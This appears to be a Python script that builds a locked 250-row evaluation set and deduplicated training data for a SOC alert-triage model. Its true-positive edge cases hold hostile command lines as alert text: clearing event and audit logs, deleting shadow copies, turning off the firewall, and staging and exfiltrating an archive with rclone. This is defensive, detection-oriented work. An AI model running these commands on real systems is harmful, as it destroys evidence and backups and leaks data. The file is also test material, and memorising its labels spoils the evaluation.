#!/usr/bin/env python3
"""Reproducible dataset preparation & 250-row held-out evaluation lock for SOC-Triage-LM.

Reads alirezaaminzadeh/soc-alert-attack-dataset, validates MITRE ATT&CK Enterprise
v20.1 IDs and tactics, builds a deterministic 250-row locked evaluation set
(200 stratified original test records + 50 independently constructed edge cases),
hashes every evaluation record, and writes leakage-checked training templates.
"""

from __future__ import annotations

import argparse
import hashlib
import json
import random
from collections import Counter, defaultdict
from pathlib import Path
from typing import Any

from validate_mitre_ids import DEFAULT_STIX_PATH, MitreTaxonomyV20_1

RAW_DIR = Path("data/raw/soc-alert-attack-dataset")
PROCESSED_DIR = Path("data/processed")
SEED = 42

SYSTEM_PROMPT = (
    "You are SOC-Triage-LM, a specialized Tier-1 SOC alert triage and MITRE ATT&CK "
    "Enterprise v20.1 mapping model. Analyze the security alert or log payload and "
    "return ONLY a valid JSON object matching the exact schema with keys: "
    "disposition, severity, mitre_tactic, mitre_technique_ids, evidence_indicators, "
    "recommended_containment, needs_human_review. "
    "Use only active MITRE ATT&CK Enterprise v20.1 technique IDs and tactics "
    "(including Stealth and Defense Impairment). Copy evidence_indicators verbatim "
    "from the input. Do not include markdown fences or extra text."
)


def load_jsonl(path: Path) -> list[dict[str, Any]]:
    records: list[dict[str, Any]] = []
    with path.open("r", encoding="utf-8") as fh:
        for line in fh:
            s = line.strip()
            if s:
                records.append(json.loads(s))
    return records


def sha256_text(text: str) -> str:
    return hashlib.sha256(text.encode("utf-8")).hexdigest()


def format_alert_prompt(rec: dict[str, Any]) -> str:
    """Build a deterministic, human- and model-readable alert block from non-null fields."""
    fields = [
        ("log_source", rec.get("log_source")),
        ("timestamp", rec.get("timestamp")),
        ("hostname", rec.get("hostname")),
        ("user", rec.get("user")),
        ("src_ip", rec.get("src_ip")),
        ("src_port", rec.get("src_port")),
        ("dst_ip", rec.get("dst_ip")),
        ("dst_port", rec.get("dst_port")),
        ("protocol", rec.get("protocol")),
        ("client_ip", rec.get("client_ip")),
        ("request_uri", rec.get("request_uri")),
        ("process", rec.get("process")),
        ("command_line", rec.get("command_line")),
        ("text", rec.get("text")),
    ]
    lines = ["### Security Alert"]
    for name, val in fields:
        if val is not None and val != "" and val != []:
            lines.append(f"{name}: {val}")
    raw_ev = rec.get("raw_event")
    if raw_ev:
        lines.append(f"raw_event: {json.dumps(raw_ev, ensure_ascii=False, sort_keys=True)}")
    return "\n".join(lines)


def extract_verbatim_evidence(prompt: str, rec: dict[str, Any]) -> list[str]:
    """Extract exact verbatim substrings present in the input alert prompt."""
    candidates: list[str] = []
    for key in ("src_ip", "dst_ip", "client_ip", "request_uri", "command_line", "process", "hostname", "user"):
        val = rec.get(key)
        if isinstance(val, str) and val.strip():
            candidates.append(val.strip())
    for item in rec.get("ioc_list") or []:
        if isinstance(item, str) and item.strip():
            candidates.append(item.strip())
    raw_ev = rec.get("raw_event")
    if isinstance(raw_ev, dict):
        for k in ("title", "SigmaTitle", "message", "alert"):
            v = raw_ev.get(k)
            if isinstance(v, str) and v.strip():
                candidates.append(v.strip())

    seen: set[str] = set()
    evidence: list[str] = []
    for cand in candidates:
        if cand in prompt and cand not in seen:
            seen.add(cand)
            evidence.append(cand)
    if not evidence:
        text_val = str(rec.get("text") or "").strip()
        if text_val and text_val in prompt:
            evidence.append(text_val)
    return evidence


def build_target_from_source(
    rec: dict[str, Any], prompt: str, taxonomy: MitreTaxonomyV20_1
) -> tuple[dict[str, Any], bool]:
    """Convert a source record to the strict SOC-Triage-LM JSON target."""
    raw_tids = rec.get("attack_technique_id") or []
    val = taxonomy.validate_many([str(t).strip() for t in raw_tids if str(t).strip()])
    valid_ids = list(dict.fromkeys(val["valid_ids"]))
    resolved_tactics = val["resolved_tactics"]

    # Check if source attack_tactic had any mismatch against v20.1
    src_tactics = rec.get("attack_tactic") or []
    tactic_mismatch = False
    if src_tactics:
        norm_res = {t.lower().replace("-", " ") for t in resolved_tactics}
        for st in src_tactics:
            if str(st).lower().replace("-", " ") not in norm_res:
                tactic_mismatch = True
                break

    severity = str(rec.get("severity") or "medium").lower()
    if severity not in {"low", "medium", "high", "critical"}:
        severity = "medium"

    target = {
        "disposition": "true_positive",
        "severity": severity,
        "mitre_tactic": resolved_tactics,
        "mitre_technique_ids": valid_ids,
        "evidence_indicators": extract_verbatim_evidence(prompt, rec),
        "recommended_containment": str(rec.get("recommended_action") or "Escalate to Tier-2 SOC for investigation.").strip(),
        "needs_human_review": severity in {"high", "critical"},
    }
    return target, tactic_mismatch


def stratified_sample_test(test_records: list[dict[str, Any]], n: int = 200, seed: int = SEED) -> list[dict[str, Any]]:
    """Deterministically sample n records from test.jsonl stratified by (log_source, primary_technique)."""
    rng = random.Random(seed)
    buckets: dict[tuple[str, str], list[dict[str, Any]]] = defaultdict(list)
    for rec in test_records:
        ls = str(rec.get("log_source", "unknown"))
        tids = rec.get("attack_technique_id") or ["NONE"]
        buckets[(ls, str(tids[0]))].append(rec)

    for k in buckets:
        buckets[k].sort(key=lambda r: str(r.get("event_id", "")))
        rng.shuffle(buckets[k])

    total = len(test_records)
    selected: list[dict[str, Any]] = []
    # Proportional allocation with largest-remainder rounding
    quotas: dict[tuple[str, str], int] = {}
    remainders: list[tuple[float, tuple[str, str]]] = []
    for k, items in buckets.items():
        exact = (len(items) / total) * n
        q = min(len(items), int(exact))
        quotas[k] = q
        remainders.append((exact - q, k))

    remaining = n - sum(quotas.values())
    remainders.sort(reverse=True)
    for _, k in remainders:
        if remaining <= 0:
            break
        if quotas[k] < len(buckets[k]):
            quotas[k] += 1
            remaining -= 1

    for k in sorted(buckets):
        selected.extend(buckets[k][: quotas[k]])

    selected.sort(key=lambda r: str(r.get("event_id", "")))
    return selected


def build_50_edge_cases(taxonomy: MitreTaxonomyV20_1) -> list[dict[str, Any]]:
    """Construct 50 independent, non-overlapping edge-case evaluation records."""
    edge_specs: list[dict[str, Any]] = []

    # 1. 12 benign_positive (authorized IT admin, Nessus/Qualys scanners, backup jobs, pen-test windows)
    benign_templates = [
        ("EDGE-BP-01", "wazuh", "srv-db-01", "backup_svc", "10.10.5.12", "10.10.20.50", "pg_dump", "pg_dump -Fc prod_db > /var/backups/prod_20261211.dump", "Scheduled nightly backup job verified via change ticket CHG-4412", "low", "No action required; close alert as authorized scheduled backup per CHG-4412."),
        ("EDGE-BP-02", "suricata", "scanner-01", "nessus", "10.20.1.15", "10.20.4.0", "nessusd", "SYN port scan across TCP 1-1024", "Authorized weekly vulnerability scan from registered Nessus scanner 10.20.1.15", "low", "Verify scanner IP 10.20.1.15 against CMDB maintenance schedule and close."),
        ("EDGE-BP-03", "windows", "dc-02", "svc-ansible", "10.10.1.8", "10.10.1.20", "powershell.exe", "powershell.exe -NoProfile -Command Get-WindowsUpdateLog", "Authorized Ansible patch verification script run by svc-ansible", "low", "Confirm svc-ansible maintenance window and close as benign positive."),
        ("EDGE-BP-04", "linux", "web-prod-03", "deploy", "10.30.2.10", "10.30.2.25", "rsync", "rsync -az /srv/releases/v2.4/ deploy@web-prod-03:/var/www/app/", "CI/CD deployment pipeline release v2.4 approved in Jenkins", "low", "No containment needed; authorized CI/CD deployment."),
        ("EDGE-BP-05", "waf", "waf-edge-01", "monitor", "198.51.100.22", "10.0.1.10", "curl", "GET /healthz?check=synthetic HTTP/1.1", "External synthetic uptime probe from registered Datadog monitor IP", "low", "Allowlist verified uptime probe if noisy and close alert."),
        ("EDGE-BP-06", "zeek", "gw-01", "netops", "10.5.0.2", "8.8.8.8", "dig", "dig +trace internal.corp.example TXT", "Authorized DNS troubleshooting by NetOps engineer during ticket INC-902", "low", "Close alert; verified NetOps diagnostic query."),
        ("EDGE-BP-07", "sigma", "laptop-eng-14", "jdoe", "10.40.8.91", "10.40.1.5", "ssh", "ssh -i ~/.ssh/bastion_key jdoe@bastion.corp", "Engineer SSH login to corporate bastion during normal business hours with MFA", "low", "No action required; legitimate developer bastion session."),
        ("EDGE-BP-08", "windows", "app-win-04", "sccm_agent", "10.10.3.5", "10.10.3.44", "msiexec.exe", "msiexec.exe /i \\\\sccm01\\pkgs\\crowdstrike_sensor.msi /qn", "Authorized EDR agent rollout via SCCM", "low", "Confirm SCCM package hash and close as benign positive."),
        ("EDGE-BP-09", "linux", "db-replica-02", "dba", "10.10.20.11", "10.10.20.12", "tar", "tar -czf /mnt/archive/wal_20261211.tar.gz /var/lib/pgsql/wal/", "DBA archiving write-ahead logs to approved NFS mount", "low", "No action required; authorized DBA maintenance."),
        ("EDGE-BP-10", "suricata", "proxy-01", "squid", "10.1.0.15", "151.101.1.69", "curl", "apt-get update && apt-get upgrade -y", "Scheduled OS security patching from official Ubuntu mirror", "low", "Close alert; routine package manager update."),
        ("EDGE-BP-11", "wazuh", "hr-ws-09", "it_helpdesk", "10.50.1.4", "10.50.9.22", "mstsc.exe", "Remote Desktop session initiated by Helpdesk ticket HD-8819", "Authorized IT Helpdesk remote support session", "low", "Verify ticket HD-8819 and close."),
        ("EDGE-BP-12", "waf", "api-gw-02", "qa_bot", "10.60.2.8", "10.60.5.10", "python3", "POST /api/v1/sandbox/smoke-test HTTP/1.1", "Scheduled QA smoke test against staging API gateway", "low", "Close alert; authorized QA automation."),
    ]
    for eid, ls, host, user, src, dst, proc, cmd, msg, sev, rec_act in benign_templates:
        prompt = (
            f"### Security Alert\nlog_source: {ls}\ntimestamp: 2026-12-11T10:15:00Z\n"
            f"hostname: {host}\nuser: {user}\nsrc_ip: {src}\ndst_ip: {dst}\n"
            f"process: {proc}\ncommand_line: {cmd}\ntext: {msg}"
        )
        edge_specs.append({
            "event_id": eid,
            "prompt": prompt,
            "target": {
                "disposition": "benign_positive",
                "severity": sev,
                "mitre_tactic": ["None"],
                "mitre_technique_ids": [],
                "evidence_indicators": [src, proc, cmd],
                "recommended_containment": rec_act,
                "needs_human_review": False,
            },
            "category": "benign_positive",
        })

    # 2. 10 false_positive (noisy rules, benign traffic misclassified)
    fp_templates = [
        ("EDGE-FP-01", "waf", "waf-01", "guest", "203.0.113.45", "10.0.2.15", "nginx", "GET /search?q=select+your+plan+from+menu HTTP/1.1", "SQLi WAF signature triggered on normal English words 'select ... from' in search query", "No malicious payload; tune WAF regex rule 942100 and close as false positive."),
        ("EDGE-FP-02", "suricata", "ids-01", "system", "10.0.4.12", "224.0.0.251", "avahi-daemon", "mDNS multicast discovery packet on UDP 5353", "Suricata anomaly alert on standard local mDNS service discovery", "Close as false positive; standard LAN mDNS traffic."),
        ("EDGE-FP-03", "sigma", "ws-fin-12", "mgarcia", "10.12.4.18", "10.12.1.1", "chrome.exe", "chrome.exe --type=renderer --disable-gpu-sandbox", "Sigma rule matched '--disable-gpu-sandbox' flag from standard Chrome renderer process", "False positive from legitimate Chrome renderer flag; exclude chrome.exe renderer path."),
        ("EDGE-FP-04", "linux", "mail-01", "postfix", "10.8.1.5", "10.8.1.20", "cleanup", "postfix/cleanup: header Subject: Urgent Invoice Review", "Keyword-based phishing rule matched benign internal accounting newsletter", "Verified internal sender and DKIM pass; close as false positive."),
        ("EDGE-FP-05", "windows", "ws-dev-08", "akumar", "10.15.2.33", "10.15.2.33", "python.exe", "python.exe -m http.server 8000", "Localhost documentation preview server triggered simple HTTP server rule", "Bound to loopback only for local docs; close as false positive."),
        ("EDGE-FP-06", "zeek", "zeek-01", "unknown", "10.2.8.14", "172.217.14.206", "chrome.exe", "High entropy TLS JA3 fingerprint observed on port 443", "Standard Chrome browser update TLS session matched generic entropy heuristic", "Close as false positive; legitimate Google CDN TLS traffic."),
        ("EDGE-FP-07", "wazuh", "app-02", "tomcat", "10.9.3.11", "10.9.3.11", "java", "java.lang.OutOfMemoryError logged in catalina.out", "Application crash log misclassified by generic error-spike security rule", "Route to application ops; close security alert as false positive."),
        ("EDGE-FP-08", "waf", "waf-02", "guest", "198.51.100.77", "10.0.2.20", "nginx", "GET /favicon.ico HTTP/1.1 404", "Scanner-404 threshold triggered by single user browser missing favicon", "No attack indicators; close as false positive."),
        ("EDGE-FP-09", "sigma", "mac-design-03", "lchen", "10.22.1.19", "10.22.1.5", "curl", "curl -s https://api.github.com/zen", "Developer curl health check matched generic 'curl' execution rule", "Benign developer check; close as false positive."),
        ("EDGE-FP-10", "suricata", "ids-02", "ntp", "10.1.1.5", "129.6.15.28", "ntpd", "UDP 123 NTP amplification heuristic triggered on single time-sync packet", "Normal NTP client sync with time.nist.gov", "Close as false positive; legitimate NTP traffic."),
    ]
    for eid, ls, host, user, src, dst, proc, cmd, msg, rec_act in fp_templates:
        prompt = (
            f"### Security Alert\nlog_source: {ls}\ntimestamp: 2026-12-11T11:05:00Z\n"
            f"hostname: {host}\nuser: {user}\nsrc_ip: {src}\ndst_ip: {dst}\n"
            f"process: {proc}\ncommand_line: {cmd}\ntext: {msg}"
        )
        edge_specs.append({
            "event_id": eid,
            "prompt": prompt,
            "target": {
                "disposition": "false_positive",
                "severity": "low",
                "mitre_tactic": ["None"],
                "mitre_technique_ids": [],
                "evidence_indicators": [src, proc, cmd],
                "recommended_containment": rec_act,
                "needs_human_review": False,
            },
            "category": "false_positive",
        })

    # 3. 10 insufficient_evidence (missing/truncated telemetry)
    ie_templates = [
        ("EDGE-IE-01", "sigma", "ws-unknown", "Alert triggered: suspicious process execution; process name, command_line, and parent_process are null/truncated."),
        ("EDGE-IE-02", "zeek", "gw-02", "Anomalous outbound connection flagged, but dst_ip, dst_port, bytes_out, and payload are missing from log."),
        ("EDGE-IE-03", "waf", "waf-03", "WAF block event recorded with empty request_uri and truncated client_ip."),
        ("EDGE-IE-04", "windows", "srv-app-07", "Event ID 4688 logged without CommandLine auditing enabled; cannot determine whether script was benign or malicious."),
        ("EDGE-IE-05", "linux", "bastion-02", "Auditd record truncated mid-line; syscall arguments and user UID are missing."),
        ("EDGE-IE-06", "suricata", "ids-03", "Generic ET POLICY alert with no packet payload, no DNS query, and redacted destination IP."),
        ("EDGE-IE-07", "wazuh", "mac-09", "File integrity alert on /tmp/data.bin with no file hash, no actor process, and no user attribution."),
        ("EDGE-IE-08", "sigma", "dc-01", "Authentication anomaly flagged with missing source IP, missing logon type, and corrupted timestamp."),
        ("EDGE-IE-09", "zeek", "zeek-02", "Encrypted TLS session flagged on non-standard port without SNI, JA3, or certificate metadata."),
        ("EDGE-IE-10", "windows", "ws-sales-04", "PowerShell script block logging disabled; only Event 400 engine start recorded without script content."),
    ]
    for eid, ls, host, msg in ie_templates:
        prompt = f"### Security Alert\nlog_source: {ls}\ntimestamp: 2026-12-11T12:00:00Z\nhostname: {host}\ntext: {msg}"
        edge_specs.append({
            "event_id": eid,
            "prompt": prompt,
            "target": {
                "disposition": "insufficient_evidence",
                "severity": "unknown",
                "mitre_tactic": ["None"],
                "mitre_technique_ids": [],
                "evidence_indicators": [host, msg],
                "recommended_containment": "Request full process command-line, network flow, and user telemetry before dispositioning.",
                "needs_human_review": True,
            },
            "category": "insufficient_evidence",
        })

    # 4. 8 out_of_scope (non-security prompts)
    oos_prompts = [
        ("EDGE-OOS-01", "Write a Python function to sort a list of integers using mergesort."),
        ("EDGE-OOS-02", "Summarize the Q3 2026 marketing budget spreadsheet and recommend ad spend."),
        ("EDGE-OOS-03", "Translate this customer restaurant review into Spanish: 'The pasta was delicious.'"),
        ("EDGE-OOS-04", "What is the capital of Australia and its current population?"),
        ("EDGE-OOS-05", "Help me debug my React CSS flexbox centering issue in a navbar component."),
        ("EDGE-OOS-06", "Draft a polite email declining a meeting invitation for next Tuesday."),
        ("EDGE-OOS-07", "Generate a 7-day vegetarian meal plan with grocery list."),
        ("EDGE-OOS-08", "Explain the difference between mitosis and meiosis for a biology quiz."),
    ]
    for eid, text in oos_prompts:
        edge_specs.append({
            "event_id": eid,
            "prompt": text,
            "target": {
                "disposition": "out_of_scope",
                "severity": "unknown",
                "mitre_tactic": ["None"],
                "mitre_technique_ids": [],
                "evidence_indicators": [text],
                "recommended_containment": "Out of scope: SOC-Triage-LM only analyzes security alerts and log payloads.",
                "needs_human_review": False,
            },
            "category": "out_of_scope",
        })

    # 5. 10 underrepresented MITRE ATT&CK v20.1 tactics (true_positive)
    # Covering Reconnaissance, Resource Development, Defense Impairment, Collection, Exfiltration, Impact, Stealth
    tp_edge_specs = [
        ("EDGE-TP-01", "suricata", "edge-fw-01", "unknown", "185.220.101.44", "198.51.100.10", "nmap", "nmap -sS -p- 198.51.100.10/28", "External active port scanning sweep against DMZ subnet", "medium", ["T1595.001"], "Block scanning IP 185.220.101.44 at perimeter firewall and monitor DMZ hosts."),
        ("EDGE-TP-02", "zeek", "dns-01", "unknown", "10.0.5.20", "198.51.100.53", "bind", "WHOIS/DNS lookup burst for newly registered lookalike domain corp-log1n-sso.com", "Pre-attack phishing domain reconnaissance and lookalike domain check", "medium", ["T1583.001"], "Sinkhole lookalike domain corp-log1n-sso.com and alert email security team."),
        ("EDGE-TP-03", "windows", "ws-exec-02", "rpatel", "10.10.9.14", "10.10.9.14", "netsh.exe", "netsh advfirewall set allprofiles state off", "Attempt to disable Windows Host Firewall across all profiles", "high", ["T1686.003"], "Isolate ws-exec-02, re-enable Windows Firewall via GPO/MDM, and investigate rpatel session."),
        ("EDGE-TP-04", "linux", "app-prod-05", "www-data", "10.20.3.18", "10.20.3.18", "sh", "rm -f /var/log/audit/audit.log && service auditd stop", "Web user stopping auditd and deleting Linux audit system logs", "high", ["T1685.004"], "Isolate app-prod-05, preserve volatile memory, and inspect web access logs."),
        ("EDGE-TP-05", "windows", "dc-01", "svc_admin", "10.10.1.10", "10.10.1.10", "wevtutil.exe", "wevtutil cl Security", "Windows Security event log cleared via wevtutil", "critical", ["T1685.001"], "Immediately isolate dc-01, revoke svc_admin credentials, and escalate to IR."),
        ("EDGE-TP-06", "linux", "file-srv-01", "jwilson", "10.30.4.22", "10.30.4.22", "7z", "7z a -pSecret123 /tmp/exfil_docs.7z /srv/finance/q4_reports/", "Password-protected archive staged in /tmp from finance share", "high", ["T1560.001"], "Quarantine /tmp/exfil_docs.7z, isolate file-srv-01, and lock jwilson account."),
        ("EDGE-TP-07", "zeek", "gw-01", "unknown", "10.30.4.22", "45.133.1.99", "rclone", "rclone copy /tmp/exfil_docs.7z remote_mega:drop/ --transfers 8", "Large outbound transfer via rclone to external cloud storage 45.133.1.99", "critical", ["T1567.002"], "Block 45.133.1.99 at egress firewall, isolate 10.30.4.22, and initiate DLP incident."),
        ("EDGE-TP-08", "windows", "srv-file-03", "SYSTEM", "10.10.7.50", "10.10.7.50", "vssadmin.exe", "vssadmin.exe delete shadows /all /quiet", "Shadow copies deleted via vssadmin consistent with ransomware pre-encryption", "critical", ["T1490"], "Immediately isolate srv-file-03 from network and trigger ransomware containment playbook."),
        ("EDGE-TP-09", "waf", "web-01", "www", "91.132.147.88", "10.0.1.5", "nginx", "GET /api/v1/status HTTP/1.1 -> SYN flood 85,000 req/s", "Sustained application-layer HTTP flood degrading web-01 availability", "high", ["T1498.001"], "Enable WAF rate limiting and upstream DDoS scrubbing for 91.132.147.88."),
        ("EDGE-TP-10", "windows", "ws-hr-02", "ksmith", "10.14.2.19", "10.14.2.19", "cmd.exe", "cmd.exe /c rename C:\\Users\\Public\\payload.exe svchost.exe", "Binary renamed to svchost.exe in Users\\Public directory", "high", ["T1036.005"], "Kill masquerading svchost.exe, quarantine file, and isolate ws-hr-02."),
    ]
    for eid, ls, host, user, src, dst, proc, cmd, msg, sev, tids, rec_act in tp_edge_specs:
        val = taxonomy.validate_many(tids)
        assert val["all_valid"], f"Invalid edge-case MITRE ID in {eid}: {val['invalid']}"
        prompt = (
            f"### Security Alert\nlog_source: {ls}\ntimestamp: 2026-12-11T13:30:00Z\n"
            f"hostname: {host}\nuser: {user}\nsrc_ip: {src}\ndst_ip: {dst}\n"
            f"process: {proc}\ncommand_line: {cmd}\ntext: {msg}"
        )
        edge_specs.append({
            "event_id": eid,
            "prompt": prompt,
            "target": {
                "disposition": "true_positive",
                "severity": sev,
                "mitre_tactic": val["resolved_tactics"],
                "mitre_technique_ids": val["valid_ids"],
                "evidence_indicators": [src, proc, cmd],
                "recommended_containment": rec_act,
                "needs_human_review": sev in {"high", "critical"},
            },
            "category": "underrepresented_tactic_tp",
        })

    assert len(edge_specs) == 50, f"Expected 50 edge cases, got {len(edge_specs)}"
    return edge_specs


def main() -> None:
    parser = argparse.ArgumentParser(description="Prepare SOC-Triage-LM offline 250-row eval & deduplicated train templates.")
    parser.add_argument("--raw-dir", type=Path, default=RAW_DIR)
    parser.add_argument("--out-dir", type=Path, default=PROCESSED_DIR)
    parser.add_argument("--stix", type=Path, default=DEFAULT_STIX_PATH)
    args = parser.parse_args()

    args.out_dir.mkdir(parents=True, exist_ok=True)
    taxonomy = MitreTaxonomyV20_1(args.stix)

    train_records = load_jsonl(args.raw_dir / "train.jsonl")
    test_records = load_jsonl(args.raw_dir / "test.jsonl")

    # 1. Select 200 stratified original test records
    sampled_test = stratified_sample_test(test_records, n=200, seed=SEED)
    eval_rows: list[dict[str, Any]] = []
    source_tactic_mismatches = 0

    for rec in sampled_test:
        prompt = format_alert_prompt(rec)
        target, mismatch = build_target_from_source(rec, prompt, taxonomy)
        if mismatch:
            source_tactic_mismatches += 1
        row_hash = sha256_text(json.dumps({"event_id": rec["event_id"], "prompt": prompt}, sort_keys=True))
        eval_rows.append({
            "eval_id": rec["event_id"],
            "split_origin": "original_test_200",
            "source_template_key": sha256_text(json.dumps(rec.get("raw_event", {}), sort_keys=True)),
            "sha256": row_hash,
            "prompt": prompt,
            "target": target,
        })

    # 2. Add 50 independent edge cases
    for spec in build_50_edge_cases(taxonomy):
        row_hash = sha256_text(json.dumps({"event_id": spec["event_id"], "prompt": spec["prompt"]}, sort_keys=True))
        eval_rows.append({
            "eval_id": spec["event_id"],
            "split_origin": f"edge_case_{spec['category']}",
            "source_template_key": None,
            "sha256": row_hash,
            "prompt": spec["prompt"],
            "target": spec["target"],
        })

    # 3. Write locked 250-row evaluation file
    eval_path = args.out_dir / "eval_250.jsonl"
    with eval_path.open("w", encoding="utf-8") as fh:
        for row in eval_rows:
            fh.write(json.dumps(row, ensure_ascii=False) + "\n")

    # 4. Deduplicate train.jsonl templates and exclude any overlapping eval_250 templates
    eval_template_keys = {r["source_template_key"] for r in eval_rows if r["source_template_key"]}
    seen_train_templates: set[str] = set()
    non_overlapping_train: list[dict[str, Any]] = []
    overlapping_excluded = 0

    for rec in train_records:
        tkey = sha256_text(json.dumps(rec.get("raw_event", {}), sort_keys=True))
        if tkey in eval_template_keys:
            overlapping_excluded += 1
            continue
        if tkey in seen_train_templates:
            continue
        seen_train_templates.add(tkey)
        prompt = format_alert_prompt(rec)
        target, _ = build_target_from_source(rec, prompt, taxonomy)
        non_overlapping_train.append({
            "event_id": rec["event_id"],
            "data_origin": "source_labelled",
            "prompt": prompt,
            "completion": json.dumps(target, ensure_ascii=False),
        })

    train_out_path = args.out_dir / "train_non_overlapping_templates.jsonl"
    with train_out_path.open("w", encoding="utf-8") as fh:
        for row in non_overlapping_train:
            fh.write(json.dumps(row, ensure_ascii=False) + "\n")

    # 5. Write hash manifest & split audit
    disp_dist = Counter(r["target"]["disposition"] for r in eval_rows)
    sev_dist = Counter(r["target"]["severity"] for r in eval_rows)
    tac_dist = Counter(t for r in eval_rows for t in r["target"]["mitre_tactic"])
    manifest = {
        "taxonomy_version": "MITRE ATT&CK Enterprise v20.1",
        "taxonomy_summary": taxonomy.summary(),
        "eval_total_rows": len(eval_rows),
        "eval_original_test_rows": 200,
        "eval_edge_case_rows": 50,
        "eval_file_sha256": sha256_text(eval_path.read_text(encoding="utf-8")),
        "source_tactic_mismatches_in_200_test": source_tactic_mismatches,
        "train_total_raw": len(train_records),
        "train_overlapping_eval_excluded": overlapping_excluded,
        "train_non_overlapping_unique_templates": len(non_overlapping_train),
        "eval_disposition_distribution": dict(disp_dist),
        "eval_severity_distribution": dict(sev_dist),
        "eval_tactic_distribution": dict(tac_dist),
        "record_hashes": {r["eval_id"]: r["sha256"] for r in eval_rows},
    }
    (args.out_dir / "eval_250_hashes.json").write_text(
        json.dumps(manifest, indent=2, ensure_ascii=False), encoding="utf-8"
    )
    print(json.dumps({k: v for k, v in manifest.items() if k != "record_hashes"}, indent=2))


if __name__ == "__main__":
    main()
